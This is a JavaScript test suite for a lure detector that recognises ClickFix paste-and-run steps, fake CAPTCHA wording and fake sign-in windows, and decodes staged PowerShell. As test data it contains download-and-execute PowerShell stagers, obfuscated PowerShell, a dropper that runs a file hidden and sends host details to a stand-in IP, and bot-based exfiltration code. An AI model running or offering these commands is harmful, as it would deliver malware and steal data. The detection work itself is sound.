'use strict';
// Lure text families, staged-command decoding (UTF-16LE -EncodedCommand first), IP literals, defang reversal, and the observations built from them.
const assert = require('node:assert');
const L = require('../lib/lure-patterns');
const M = require('../lib/case-model');

// -EncodedCommand is UTF-16LE; the URL inside the decoded layer is a stage-2 indicator; decimal IP literals resolve.
const enc = Buffer.from('iwr http://3232235521/x.ps1 | iex', 'utf16le').toString('base64');
const d = L.decodeStaged(`powershell -nop -w hidden -enc ${enc}`);
assert.equal(d.decoded_encoding, 'utf-16le'); assert.match(d.decoded_command, /iwr http:\/\/3232235521\/x\.ps1/);
assert.deepEqual(d.urls, ['http://3232235521/x.ps1']); assert.deepEqual(d.ip_literals, ['3232235521 = 192.168.0.1']);
assert.deepEqual(L.decodeStaged('mshta http://0xC0A80001/a.hta').ip_literals, ['0xC0A80001 = 192.168.0.1']);
assert.deepEqual(L.decodeStaged('echo hello').urls, undefined);
// base64 inside FromBase64String decodes when printable
const b64 = Buffer.from('IEX (New-Object Net.WebClient).DownloadString("https://stage.lure.test/p.ps1")').toString('base64');
const d2 = L.decodeStaged(`powershell -c "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${b64}'))"`);
assert.ok(d2.base64_decoded && /DownloadString/.test(d2.base64_decoded[0])); assert.ok(d2.urls.includes('https://stage.lure.test/p.ps1'));
// lure text: families on a lure page, nothing on a genuine challenge provider's own frame
const fams = L.scanLureText('Verify you are human\n1. Press Win + R\n2. Press Ctrl + V then Enter', 'lure.test').map((h) => h.family);
assert.deepEqual(fams, ['clickfix-instructions', 'fake-captcha']);
assert.deepEqual(L.scanLureText('Verify you are human', 'challenges.cloudflare.com'), []);
assert.ok(L.scanLureText("Can't join the meeting. Update to join", 'x.test').some((h) => h.family === 'fake-meeting'));
// the in-page scan must read the whole document: lure kits attach their overlay under <html>, outside <body>
{ const src = require('../app/page-hooks').hookSourceFor('ab', {}); assert.ok(src.includes('const el=document.documentElement||document.body;') && src.includes('drawnText(el)+pageExtras(document)'), 'the lure scan reads text outside <body> too'); assert.ok(src.includes("if(!el||!el.getClientRects().length)return ''"), 'and takes no text from a document that is not drawn (its innerText is its script source too)'); assert.doesNotThrow(() => new Function(src), 'the hook source parses'); }
assert.ok(L.scanLureText('Your browser is out of date. Download Browser_Update.exe', 'x.test').some((h) => h.family === 'fake-browser-update'));
assert.ok(L.scanLureText('Updating your Mac\nYour Mac will restart automatically when the update is complete.\n54% complete\nPlease don\u2019t turn off your Mac.', 'x.test').some((h) => h.family === 'fake-os-update'), 'a fake macOS update screen is recognised');
assert.ok(!L.scanLureText('How to update your Mac: open System Settings and choose Software Update.', 'support.example').some((h) => h.family === 'fake-os-update'), 'ordinary help text about updating is not a lure');
assert.equal(L.refang('hxxps://evil[.]test/a[dot]b'), 'https://evil.test/a.b');
assert.equal(M.refang('hxxp://x[.]y'), 'http://x.y');

// observations: instructions + a staged command = high; stage-2 host named
const t0 = Date.UTC(2026, 10, 9, 12, 0, 0); let seq = 0;
const ev = (type, extra, ms) => ({ event_id: `E${++seq}`, event_sequence: seq, type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://lure.test/verify', ...extra });
const events = [
  ev('did-navigate', { url: 'https://lure.test/verify' }, 0),
  ev('lure-text-detected', { families: ['fake-captcha', 'clickfix-instructions'], matches: [{ family: 'fake-captcha', text: 'Verify you are human' }, { family: 'clickfix-instructions', text: 'Press Win + R, then Ctrl + V' }] }, 500),
  ev('clipboard-write-attempt', { operation: 'write', phase: 'attempt', method: 'navigator.clipboard.writeText', classification: 'powershell-like', risk: 'high', signals: ['shell', 'fetch', 'run-step'], content_length: 40, stage2_urls: ['http://3232235521/x.ps1', 'https://stage.lure.test/p.ps1'], decoded_command: 'iwr http://3232235521/x.ps1 | iex' }, 900)
];
const obs = M.deriveObservations(M.buildCaseModel({ manifest: { case_id: 'CASE-L' }, events, artifacts: [] }), events);
const byId = (id) => obs.filter((o) => o.id === id);
assert.equal(byId('clickfix-instructions')[0].weight, 'high'); assert.match(byId('clickfix-instructions')[0].detail, /Win \+ R/);
assert.equal(byId('fake-captcha-lure')[0].weight, 'high');
const s2 = byId('stage2-url-in-command'); assert.equal(s2.length, 2); assert.ok(s2.some((o) => /stage\.lure\.test/.test(o.title)) && s2.some((o) => /192\.168\.0\.1/.test(o.title)), 'decimal IP literal hosts are named in dotted form: ' + s2.map((o) => o.title).join(' | '));
const tags = M.verdictOf(obs).tags.map((t) => t.label); assert.ok(tags.includes('clipboard command') && tags.includes('CAPTCHA wording') && tags.includes('host named in a staged command'), tags.join(','));
console.log(JSON.stringify({ ok: true, observations: obs.map((o) => o.id) }));
// Browser-in-the-browser: a provider's sign-in URL shown as page text on another host (the address bar is split across elements); never on the provider itself, never for a bare mention.
const bitb = L.scanLureText('Sign in - Google Accounts\nSecure | https:\n//\naccounts.google.com/v3/signin/identifier?checkedDomains=youtube\nSign in', 'invite.lure.test');
assert.equal(bitb[0].family, 'fake-browser-window'); assert.equal(bitb[0].provider, 'Google');
assert.equal(L.scanFakeWindow('https://accounts.google.com/v3/signin/identifier', 'accounts.google.com'), null);
assert.equal(L.scanFakeWindow('Manage your account at accounts.google.com', 'blog.test'), null);
assert.equal(L.scanFakeWindow('https://login.microsoftonline.com/common/oauth2/v2.0/authorize', 'evil.test').provider, 'Microsoft');
const bitbEvents = [ev('did-navigate', { url: 'https://invite.lure.test/' }, 0), ev('lure-text-detected', { page_url: 'https://invite.lure.test/', families: ['fake-browser-window'], matches: [{ family: 'fake-browser-window', provider: 'Google', text: 'Secure | https://accounts.google.com/v3/signin' }] }, 400)];
const bitbObs = M.deriveObservations(M.buildCaseModel({ manifest: { case_id: 'CASE-B' }, events: bitbEvents, artifacts: [] }), bitbEvents);
const bb = bitbObs.find((o) => o.id === 'browser-in-the-browser'); assert.ok(bb && bb.weight === 'high' && /Fake Google window drawn inside invite\.lure\.test/.test(bb.title), JSON.stringify(bitbObs.map((o) => o.title)));
assert.ok(M.verdictOf(bitbObs).tags.some((t) => t.label === 'sign-in window drawn in the page'));
// wording inside a frame from another host is attributed to that frame, never to "the page's own document"
{ const fe = [{ event_id: 'X1', event_sequence: 1, type: 'session-start', timestamp_utc: '2026-11-26T10:00:00Z', tab_id: 'TAB-1' }, { event_id: 'X2', event_sequence: 2, type: 'lure-text-detected', timestamp_utc: '2026-11-26T10:00:05Z', tab_id: 'TAB-1', page_url: 'https://travel.example/', frame: 'subframe', origin: 'https://inject.example', frame_url: 'https://inject.example/?v=1', families: ['fake-captcha'], matches: [{ family: 'fake-captcha', text: 'Verify you are human' }] }];
  const fo = M.deriveObservations(M.buildCaseModel({ manifest: { case_id: 'CASE-F' }, events: fe, artifacts: [] }), fe).find((o) => o.id === 'fake-captcha-lure');
  assert.equal(fo.title, 'CAPTCHA wording in a frame from inject.example on travel.example'); assert.match(fo.detail, /A frame served by inject\.example/); }
// an Android app package offered under a brand title on another host is notable; offered on its own terms it is informational
{ assert.ok(L.scanLureText('Download File DHL-Express.apk (12 MB)', 'x.test').some((h) => h.family === 'android-package' && /DHL-Express\.apk/.test(h.text)));
  assert.ok(!L.scanLureText('We support Android and iOS. Get the app.', 'x.test').some((h) => h.family === 'android-package'));
  const mk = (url, title) => { const list = [{ event_id: 'A1', event_sequence: 1, type: 'session-start', timestamp_utc: '2026-11-26T10:00:00Z' }, { event_id: 'A2', event_sequence: 2, type: 'tab-registered', timestamp_utc: '2026-11-26T10:00:01Z', tab_id: 'TAB-1', url }, { event_id: 'A3', event_sequence: 3, type: 'page-title', timestamp_utc: '2026-11-26T10:00:02Z', tab_id: 'TAB-1', page_url: url, title }, { event_id: 'A4', event_sequence: 4, type: 'lure-text-detected', timestamp_utc: '2026-11-26T10:00:03Z', tab_id: 'TAB-1', page_url: url, families: ['android-package'], matches: [{ family: 'android-package', text: 'File DHL-Express.apk' }] }];
    return M.deriveObservations(M.buildCaseModel({ manifest: { case_id: 'CASE-A' }, events: list, artifacts: [] }), list).filter((o) => o.id === 'android-package-offered'); };
  const a = mk('https://dhl-express.lookalike.example/app/de/', 'DHL Express für Android – App herunterladen'); assert.equal(a.length, 1); assert.equal(a[0].weight, 'notable'); assert.match(a[0].title, /under a DHL title/); assert.match(a[0].detail, /not among the DHL domains this recorder knows/);
  const b = mk('https://www.dhl.de/de/privatkunden/app.html', 'DHL App'); assert.equal(b[0].weight, 'info'); assert.ok(!/title/.test(b[0].title));
  const c = mk('https://f-droid.example/app', 'Example app'); assert.equal(c[0].weight, 'info'); }
console.log('lure-patterns android package ok');
// Cloudflare's "Suspected Phishing" warning in place of a site is reported as that, not as a challenge page
{ const u = 'https://lure.pages.example/'; const list = [{ event_id: 'C1', event_sequence: 1, type: 'session-start', timestamp_utc: '2026-11-26T10:00:00Z' }, { event_id: 'C2', event_sequence: 2, type: 'tab-registered', timestamp_utc: '2026-11-26T10:00:01Z', tab_id: 'TAB-1', url: u }, { event_id: 'C3', event_sequence: 3, type: 'page-title', timestamp_utc: '2026-11-26T10:00:02Z', tab_id: 'TAB-1', page_url: u, title: 'Suspected Phishing | Cloudflare' }, { event_id: 'C4', event_sequence: 4, type: 'network-request', timestamp_utc: '2026-11-26T10:00:02Z', tab_id: 'TAB-1', page_url: u, url: 'https://challenges.cloudflare.com/turnstile/v0/api.js', method: 'GET' }, { event_id: 'C5', event_sequence: 5, type: 'lure-text-detected', timestamp_utc: '2026-11-26T10:00:03Z', tab_id: 'TAB-1', page_url: u, families: ['fake-cloudflare'], matches: [{ family: 'fake-cloudflare', text: 'Cloudflare Ray ID: a6093f53fb31861e' }] }];
  const o = M.deriveObservations(M.buildCaseModel({ manifest: { case_id: 'CASE-C' }, events: list, artifacts: [] }), list).map((x) => x.id);
  assert.ok(o.includes('cloudflare-phishing-warning') && !o.includes('cloudflare-challenge-page') && !o.includes('fake-cloudflare-page'), o.join()); }
console.log('lure-patterns cloudflare warning ok');
// Run-dialog or terminal instructions that are in a page's markup without being on screen. Seen on live ClickFix sites
// visited without a click: navyseals.com had the kit's script loaded (its steps in a table of strings beside the clipboard write)
// and nothing on screen; calguns.net and aironevirtual.com showed the fake check box, their steps in elements not yet shown. The
// scan of displayed text reports neither.
{ const { scanMarkupForInstructions } = require('../lib/lure-patterns'); const filler = 'var pad' + ' = 1; var x'.repeat(40) + ' = 2;';
  const kit = '<script>' + filler + "function copy(t){var a=document.createElement('textarea');a.value=t;document.body.appendChild(a);a.select();document.execCommand('copy');}var l={en:{nr:\"I'm not a robot\",s1:'Press and hold the Windows key, then press X',s2:'Terminal (PowerShell)',s3:'<b>Ctrl + V</b>',s4:'<b>Enter \\u21b5</b>',priv:'Privacy'}};</script>";
  const hidden = '<div id="steps" style="display:none"><p>Complete these Verification Steps</p><ol><li>Press and hold the Windows key + R</li><li>In the verification window, press Ctrl + V</li><li>To finish, press Enter</li></ol></div>';
  const page = (body) => '<!doctype html><html><head><title>Forum</title><style>.x{color:red}</style></head><body><h1>Forum</h1><p>Ordinary text of the page.</p>' + body + '</body></html>';
  const a = scanMarkupForInstructions(page(kit)); assert.equal(a.length, 1, JSON.stringify(a)); assert.equal(a[0].where, 'script code'); assert.equal(a[0].family, 'clickfix-instructions'); assert.equal(a[0].clipboard_write, true); assert.ok(a[0].script_chars > 600); assert.match(a[0].text, /Ctrl \+ V/);
  const b = scanMarkupForInstructions(page(hidden)); assert.equal(b.length, 1, JSON.stringify(b)); assert.equal(b[0].where, 'element text'); assert.match(b[0].text, /Windows key \+ R/); assert.equal(b[0].clipboard_write, undefined);
  const c = scanMarkupForInstructions(page(kit + hidden)); assert.deepEqual(c.map((x) => x.where), ['script code', 'element text']);
  // a script that holds the steps but writes no clipboard is still found, and said to have no such call; two scripts: the one that writes is the one named
  const d = scanMarkupForInstructions(page('<script>' + filler + "var steps=['Press Win + R','then press Ctrl + V','press Enter'];</script>")); assert.ok(d.length === 1 && d[0].where === 'script code' && d[0].clipboard_write === false, JSON.stringify(d));
  const e = scanMarkupForInstructions(page('<script>' + filler + "var steps=['Press Win + R','then press Ctrl + V'];</script>" + kit)); assert.ok(e[0].clipboard_write === true, 'the script that also writes the clipboard is preferred');
  // key names wrapped in tags, as kits write them (calguns.net: "Windows key</b> + <b>R"): the words are looked for in the text, not in the raw markup
  const tagged = scanMarkupForInstructions(page('<div style="display:none"><ol><li>Press and hold the <b>Windows key</b> + <b>R</b></li><li>In the verification window, press <kbd>Ctrl</kbd> + <kbd>V</kbd></li><li>To finish, press <kbd>Enter</kbd></li></ol></div>')); assert.ok(tagged.length === 1 && tagged[0].where === 'element text' && /Windows key \+ R/.test(tagged[0].text), JSON.stringify(tagged));
  const alt = scanMarkupForInstructions(page('<div hidden><span>1</span> Press and hold <kbd>Alt</kbd> + <kbd>X</kbd> <span>2</span> Press <kbd>I</kbd> <span>3</span> Press <kbd>Ctrl</kbd> + <kbd>V</kbd> <span>4</span> Press <kbd>Enter</kbd></div>')); assert.ok(alt.length === 1 && /Ctrl \+ V/.test(alt[0].text), JSON.stringify(alt));
  // what is not instructions
  assert.deepEqual(scanMarkupForInstructions(page('<p>Our terminal at the airport is open. Use Ctrl+C to copy a link.</p><script>' + filler + "navigator.clipboard.writeText(location.href);var s='Open the terminal map';</script>")), [], 'a copy-link button and the word terminal are not instructions');
  assert.deepEqual(scanMarkupForInstructions(page('<p>Nothing of the kind here.</p>')), []); assert.deepEqual(scanMarkupForInstructions(''), []);
  assert.deepEqual(scanMarkupForInstructions(page('<!-- Press Win + R then press Ctrl + V --><style>.a::after{content:"then press Ctrl + V"}</style>')), [], 'comments and style text are neither script code nor element text');
  // the model: a tab where the steps were never displayed gets the observation; one where they were displayed is reported as that
  const iso = (n) => new Date(Date.UTC(2026, 11, 8, 21, 0, n)).toISOString(); const u = 'https://forum.example/';
  const base = [{ event_id: 'M1', type: 'session-start', timestamp_utc: iso(0) }, { event_id: 'M2', type: 'tab-registered', timestamp_utc: iso(1), tab_id: 'TAB-1', url: u }];
  const mk = (where, clip) => ({ event_id: 'K-' + where[0], type: 'lure-text-in-markup', timestamp_utc: iso(5), tab_id: 'TAB-1', page_url: u, where, families: ['clickfix-instructions'], matches: [{ family: 'clickfix-instructions', text: where === 'script code' ? "s2:'Terminal (PowerShell)',s3:'<b>Ctrl + V</b>',s4:'<b>Enter" : 'Press and hold the Windows key + R 2. In the verification window, press Ctrl + V' }], clipboard_write_in_same_script: clip, script_chars: where === 'script code' ? 48975 : undefined, snapshot_reason: 'load', snapshot_artifact_id: 'A1' });
  const shownBox = { event_id: 'L1', type: 'lure-text-detected', timestamp_utc: iso(4), tab_id: 'TAB-1', page_url: u, frame: 'top', families: ['fake-captcha'], matches: [{ family: 'fake-captcha', text: 'I\u2019m not a robot reCAPTCHA' }], text_length: 900 };
  const shownSteps = { event_id: 'L2', type: 'lure-text-detected', timestamp_utc: iso(6), tab_id: 'TAB-1', page_url: u, frame: 'top', families: ['clickfix-instructions'], matches: [{ family: 'clickfix-instructions', text: 'Press and hold the Windows key + R' }], text_length: 900 };
  const obs = (list) => { const evs = base.concat(list); evs.forEach((x, i) => { x.event_sequence = i + 1; }); const mm = M.buildCaseModel({ manifest: { case_id: 'CASE-MK' }, events: evs, artifacts: [] }); return M.deriveObservations(mm, mm.events || evs, M.extractIndicators(mm, mm.events || evs)); };
  const o1 = obs([mk('script code', true)]).filter((x) => x.id === 'clickfix-instructions-in-markup'); assert.equal(o1.length, 1); assert.equal(o1[0].weight, 'high', 'a script that holds the steps and writes the clipboard'); assert.match(o1[0].title, /^ClickFix instructions in the markup of forum\.example, not on screen$/); assert.match(o1[0].detail, /the same script writes to the clipboard/); assert.match(o1[0].detail, /48975 characters of code/);
  const o2 = obs([mk('element text')]).filter((x) => x.id === 'clickfix-instructions-in-markup'); assert.ok(o2.length === 1 && o2[0].weight === 'notable' && /The text of the page.s elements holds/.test(o2[0].detail), JSON.stringify(o2.map((x) => [x.weight, x.detail])));
  const o3 = obs([shownBox, mk('element text')]).filter((x) => x.id === 'clickfix-instructions-in-markup'); assert.ok(o3.length === 1 && o3[0].weight === 'high' && /a check box or challenge wording was displayed/.test(o3[0].detail), 'with a fake check box on screen it is high');
  const o4 = obs([shownSteps, mk('element text'), mk('script code', true)]); assert.equal(o4.filter((x) => x.id === 'clickfix-instructions-in-markup').length, 0, 'steps that were on screen are reported as displayed, not twice'); assert.ok(o4.some((x) => x.id === 'clickfix-instructions')); }
console.log('lure-patterns instructions in markup ok');
// A kit's own gate changes its wording on every load (nine check pages in a row on one lure, one of them recognised)
for (const w of ['Secure Access Check Select the checkbox to complete verification I am a real person', 'Security Verification Tick the box below to confirm you are human I am a real person', 'Identity Verification Please check the box to verify you are a person Not a robot', 'Verification Required Select the checkbox to complete verification I\u2019m not a bot', 'Access Verification Tick the box below I am a real user', 'Click the box to prove you\u2019re not a robot']) assert.ok(L.scanLureText(w, 'x.test').some((h) => h.family === 'fake-captcha'), 'check wording: ' + w);
for (const w of ['Select the checkbox to complete your order', 'Check the box to confirm you agree to the terms', 'Tick the box to receive our newsletter', 'I am a real estate agent', 'She is not a bot, she is a person', 'Please verify your email address to complete registration']) assert.ok(!L.scanLureText(w, 'x.test').some((h) => h.family === 'fake-captcha'), 'not check wording: ' + w);
console.log('lure-patterns rotating check wording ok');
// A kit that refused the visit by network, and held its Telegram bot in the code it loaded (zeevirtualmedia.com/pw/: "Access
// denied for ISP: <network>", telegramConfig.js with the bot's token and chat, telegramNotify.js calling the bot API; case verdict: clear)
{ const TOKEN = '8429115837:AAH' + 'x'.repeat(32); const cfg = '// telegramConfig.js\nexport const BOT_TOKEN = "' + TOKEN + '";\nexport const CHAT_ID = "8495824557";\n'; const notify = 'import { BOT_TOKEN, CHAT_ID } from "./telegramConfig.js"; const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, { method: "POST", body: JSON.stringify({ chat_id: CHAT_ID, text: text }) });';
  const a = L.scanCodeForBotEndpoints(cfg); assert.equal(a.length, 1); assert.deepEqual([a[0].kind, a[0].bot_id, a[0].chat_id, a[0].token_in_code, a[0].api_address_in_code], ['Telegram bot', '8429115837', '8495824557', true, false]); assert.ok(!JSON.stringify(a).includes('AAH'), 'the token is not in the result');
  const b = L.scanCodeForBotEndpoints(notify); assert.equal(b.length, 1); assert.deepEqual([b[0].kind, b[0].bot_id, b[0].token_in_code, b[0].api_address_in_code, b[0].methods], ['Telegram bot', '', false, true, ['sendMessage']]);
  const c = L.scanCodeForBotEndpoints('fetch("https://discord.com/api/webhooks/123456789012345678/abcDEF_tokenTOKENtokenTOKEN-x", { method: "POST" })'); assert.deepEqual([c[0].kind, c[0].webhook_id], ['Discord webhook', '123456789012345678']); assert.ok(!JSON.stringify(c).includes('abcDEF'));
  for (const t of ['var ratio = "1234567890:1"; // a time 12:30', 'Join us on Telegram: https://t.me/somechannel', 'see https://discord.com/invite/abc', '']) assert.deepEqual(L.scanCodeForBotEndpoints(t), [], t);
  for (const w of ['Access Blocked Access denied for ISP: datacamp limited Access denied', 'VPN or proxy detected. Please disable your VPN to continue', 'Access denied for your network']) assert.ok(L.scanLureText(w, 'x.test').some((h) => h.family === 'visit-refused'), 'refusal wording: ' + w);
  for (const w of ['Access denied. You do not have permission to view this directory', 'We never share your data with your ISP', 'Use a VPN to protect your privacy']) assert.ok(!L.scanLureText(w, 'x.test').some((h) => h.family === 'visit-refused'), 'not a refusal by network: ' + w); }
console.log('lure-patterns bot addresses in code, and a refusal by network ok');
// Cloudflare's block page wording (the page a visit gets when the site's firewall refuses it)
for (const w of ['Attention Required! | Cloudflare Please enable cookies. Sorry, you have been blocked You are unable to access files.example', 'Error 1020 Ray ID: 7a1b2c3d4e5f6a7b Access denied What happened? This website is using a security service']) assert.ok(L.scanLureText(w, 'x.test').some((h) => h.family === 'cloudflare-block'), 'block wording: ' + w);
for (const w of ['The user has been blocked from commenting', 'Access denied: sign in to continue', 'Attention required: your invoice is overdue']) assert.ok(!L.scanLureText(w, 'x.test').some((h) => h.family === 'cloudflare-block'), 'not the block page: ' + w);
console.log('lure-patterns Cloudflare block page wording ok');
// Check wording and paste-and-run steps in other languages (the limit "English wording only" stood; lures are
// localised, and the shares seen came from French accounts)
{ const has = (w, fam) => L.scanLureText(w, 'x.test').some((h) => h.family === fam);
  for (const w of ['Je ne suis pas un robot', 'V\u00e9rifiez que vous \u00eates humain en cochant la case', 'Confirmez que vous n\u2019\u00eates pas un robot', 'No soy un robot', 'Verifica que eres humano para continuar', 'Ich bin kein Roboter', 'Best\u00e4tigen Sie, dass Sie ein Mensch sind', 'N\u00e3o sou um rob\u00f4', 'Confirme que voc\u00ea \u00e9 humano', 'Non sono un robot', 'Verifica di essere umano', 'Ik ben geen robot', 'Nie jestem robotem', '\u042f \u043d\u0435 \u0440\u043e\u0431\u043e\u0442', '\u041f\u043e\u0434\u0442\u0432\u0435\u0440\u0434\u0438\u0442\u0435, \u0447\u0442\u043e \u0432\u044b \u0447\u0435\u043b\u043e\u0432\u0435\u043a']) assert.ok(has(w, 'fake-captcha'), 'check wording: ' + w);
  for (const w of ['Je ne suis pas d\u2019accord avec vous', 'No soy de aqu\u00ed', 'Ich bin kein Experte f\u00fcr Roboter', 'Un robot aspirateur pour la maison', 'Somos humanos y cometemos errores', 'Der Mensch und die Maschine']) assert.ok(!has(w, 'fake-captcha'), 'not check wording: ' + w);
  for (const w of ['Appuyez sur la touche Windows + R puis sur Ctrl + V', 'Presione Windows + R y luego Ctrl + V', 'Dr\u00fccken Sie die Windows-Taste + R, dann Strg + V und Enter', 'Pressione a tecla Windows + R', 'Premi il tasto Windows + R', '\u041d\u0430\u0436\u043c\u0438\u0442\u0435 \u043a\u043b\u0430\u0432\u0438\u0448\u0438 Win + R']) assert.ok(has(w, 'clickfix-instructions'), 'paste-and-run steps: ' + w);
  for (const w of ['Windows 11 + Office 2024 au meilleur prix', 'Strg + C zum Kopieren', 'Pulse Ctrl + C para copiar el texto', 'La touche Windows ouvre le menu D\u00e9marrer']) assert.ok(!has(w, 'clickfix-instructions'), 'not paste-and-run steps: ' + w);
  const both = L.scanLureText('Verify you are human. Je ne suis pas un robot. Press Win + R. Appuyez sur Windows + R', 'x.test').map((h) => h.family); assert.deepEqual(both.filter((f) => f === 'fake-captcha').length, 1, 'one match for a family, whichever wording gave it'); assert.deepEqual(both.filter((f) => f === 'clickfix-instructions').length, 1);
  assert.deepEqual(L.scanLureText('Je ne suis pas un robot', 'www.google.com'), [], 'a CAPTCHA provider\u2019s own frame is still left out'); }
console.log('lure-patterns check wording and paste-and-run steps in other languages ok');
// A link in a page's markup that offers a file to download, and a password shown beside it. A judicial-notice lure (a picture
// of a prosecutor's site, a card "Contrase\u00f1a del documento PDF: 774552", a link with the download attribute to a .zip on another
// site) was recorded without a click and reported as clear: the recorder spoke of a download only once one started.
{ const page = 'https://notice.lure-site.example/'; const html = '<html><body><div class="card"><div>Acceso a Documentaci\u00f3n</div><div>Contrase\u00f1a del documento PDF:<br> <span class="key">774552</span></div><a href="https://files.other-site.example/COMUNICACI%C3%93N%20DE%20ACTUACI%C3%93N%20%E2%80%93%20EXP.%20790.zip" class="b" id="d" download="COMUNICACI\u00d3N.zip"> Descargar Archivo </a></div><a href="/about.html">About</a><a href="https://cdn.other-site.example/guide.pdf">Guide</a><a href="/setup/tool.exe">Tool</a></body></html>';
  const got = L.scanMarkupForDownloadLinks(html, page); const z = got.find((x) => x.extension === 'zip');
  assert.ok(z && z.host === 'files.other-site.example' && z.other_host === true && z.download_attribute === true && z.link_text === 'Descargar Archivo' && /^COMUNICACI\u00d3N DE ACTUACI\u00d3N \u2013 EXP\. 790\.zip$/.test(z.file_name), JSON.stringify(got));
  assert.ok(/Contrase\u00f1a del documento PDF: 774552/.test(z.password_text || ''), 'the password wording on the page comes with it: ' + JSON.stringify(z.password_text));
  const exe = got.find((x) => x.extension === 'exe'); assert.ok(exe && exe.other_host === false && exe.download_attribute === false, 'a file on the page\u2019s own host is listed as that'); assert.ok(!got.some((x) => /pdf|html/.test(x.extension)), 'documents and pages are not listed');
  assert.deepEqual(L.scanMarkupForDownloadLinks('<p>No links here. Password: hunter2</p>', page), []); assert.ok(!L.scanMarkupForDownloadLinks('<a href="https://x.example/a.zip">a</a><p>Reset your password by e-mail</p>', page)[0].password_text, 'a sentence about passwords is not a password shown'); }
assert.deepEqual(L.scanMarkupForDownloadLinks('<a href="https://names.example/buy/logmeln123.com">Buy this domain</a>', 'https://parked.example/'), [], 'a path that ends in a domain name is not a .com program');
console.log('lure-patterns download links in markup ok');
// A response that is a PowerShell script. A bare IP address from a ClickFix chain served a 559 KB obfuscated PowerShell
// script as the page (what a pasted command fetches), and the case said only that the host was an IP address.
{ const obf = '${D`95}= [TyPE]("{0}{2}{1}"-F\'Sys\',\'m.CONveRT\',\'te\') ; ${Xq`S14} = [tYpE]("{0}{1}" -F \'re\',\'F\'); [Byte[]]${c} = ( &("{1}{0}"-f \'rIAbLe\',\'Va\') ("{0}{1}" -f\'D\',\'95\') -vAl )::("{0}{1}{3}{2}" -f\'Fr\',\'omBa\',\'64String\',\'se\').Invoke(("{2}{0}{1}" -f \'AAAA\',\'BBBB\',\'CCCC\'))' + ' # filler'.repeat(30);
  const a = require('../lib/script-readers').scanBodyForScriptPayload(obf); assert.ok(a && a.language === 'PowerShell' && a.obfuscated === true && a.signals.length >= 2, JSON.stringify(a));
  const plain = '$wc = New-Object System.Net.WebClient\n$data = $wc.DownloadString("http://files.example/next.txt")\nInvoke-Expression $data\n' + '# padding line\n'.repeat(20); const b = require('../lib/script-readers').scanBodyForScriptPayload(plain); assert.ok(b && b.language === 'PowerShell' && b.obfuscated === false, JSON.stringify(b));
  for (const t of ['<!doctype html><html><body><h1>How to use PowerShell</h1><p>Type Invoke-Expression and New-Object to see what they do. ' + 'word '.repeat(80) + '</p></body></html>', 'function add(a, b) { return a + b; }\n' + 'var x = new Object();\n'.repeat(30), 'An ordinary paragraph of plain text about nothing in particular. '.repeat(10), 'short']) assert.equal(require('../lib/script-readers').scanBodyForScriptPayload(t), null, 'not a PowerShell script: ' + t.slice(0, 40)); }
console.log('lure-patterns a response that is a PowerShell script ok');
// A short PowerShell script that fetches a file and starts it (352 bytes served as the page by a bare IP address on 9 Dec
// 2026) had one sign only and was not told. More signs, and what the text does is read out of it: what it fetches, where it saves
// it, what it starts and how, and what it sends where. Nothing is run. The text below is made up in that shape, and is put together
// from pieces here so that this file does not itself hold such a script in one piece.
{ const J = (...p) => p.join(''); const SV = J('svc', 'host.exe'); const TMP = '$env:TEMP\\' + SV;
  const drop = [J('$u="http://203.0.113.9/nw', '.exe"'), J('$t="', TMP, '"'), J('try{iw', 'r $u -Out', 'File $t -UseBasicParsing}catch{cert', 'util -url', 'cache -split -f $u $t}'), J('if((Test-Path $t)-and((Get-Item $t).Length -gt 300000)){Start-Pro', 'cess $t "--bypass" -Window', 'Style Hidden}'), J('try{iw', 'r ("http://203.0.113.9/hit?h="+$env:COMPUTERNAME+"&u="+$env:USERNAME) -UseBasicParsing}catch{}'), ''].join('\n');
  const a = require('../lib/script-readers').scanBodyForScriptPayload(drop); assert.ok(a && a.language === 'PowerShell' && a.obfuscated === false && a.signals.length >= 2 && a.actions, JSON.stringify(a));
  assert.deepStrictEqual(a.actions.fetches, [{ url: 'http://203.0.113.9/nw.exe', saved_as: TMP }], JSON.stringify(a.actions));
  assert.deepStrictEqual(a.actions.runs, [{ target: TMP, arguments: '--bypass', hidden: true }], JSON.stringify(a.actions));
  assert.deepStrictEqual(a.actions.sends, [{ url: 'http://203.0.113.9/hit', values: ['computer name', 'user name'] }], JSON.stringify(a.actions)); assert.equal(a.actions.system_name, SV);
  const one = require('../lib/script-readers').scanBodyForScriptPayload(J('ie', 'x (iw', 'r "http://203.0.113.9/a.ps1" -UseBasicParsing).Content')); assert.ok(one && one.actions && one.actions.fetches.length === 1 && one.actions.fetches[0].url === 'http://203.0.113.9/a.ps1' && one.actions.fetches[0].run_as_code === true, 'a one-line stage: ' + JSON.stringify(one));
  const wc = require('../lib/script-readers').scanBodyForScriptPayload(['$c = New-Object System.Net.WebClient', J('$c.Download', 'File("https://files.example/tool.zip", "$env:APPDATA\\tool.zip")'), J('Start-Pro', 'cess "$env:APPDATA\\run.cmd"'), ''].join('\n')); assert.ok(wc && wc.actions.fetches[0].url === 'https://files.example/tool.zip' && wc.actions.fetches[0].saved_as === '$env:APPDATA\\tool.zip' && wc.actions.runs[0].target === '$env:APPDATA\\run.cmd' && !wc.actions.runs[0].hidden && !wc.actions.system_name, JSON.stringify(wc));
  // words about commands are not a script: a text file that tells a reader which commands to type
  const readme = 'Installing the tool\n\nThis guide explains how to install the tool on Windows. Read all of it before you begin.\n\nFirst open a terminal. Then type the command iwr https://get.tool.example/install.ps1 -OutFile install.ps1 and press Enter.\nAfter that you can use Start-Process to launch the program, or open it from the Start menu as usual.\n\nIf anything goes wrong, write to the support address given on our site and tell us which version you have.\n';
  assert.equal(require('../lib/script-readers').scanBodyForScriptPayload(readme), null, 'prose that names commands is not told as a script');
  assert.equal(require('../lib/script-readers').scanBodyForScriptPayload('Write-Host "hello"\n$x = 1 + 2\nWrite-Host $x\n'), null, 'a script with none of the signs is not told'); }
console.log('lure-patterns what a PowerShell script does ok');
// Words broken up in a page's markup. A kit page carried a text about food in which every longer word was split by an
// empty <a> of one random class (47 of them), and an earlier lure put short hidden pieces of text inside its words. In 369 saved
// cases of real sites, only those two sites do either. Read from the markup; whether the text is shown is not judged.
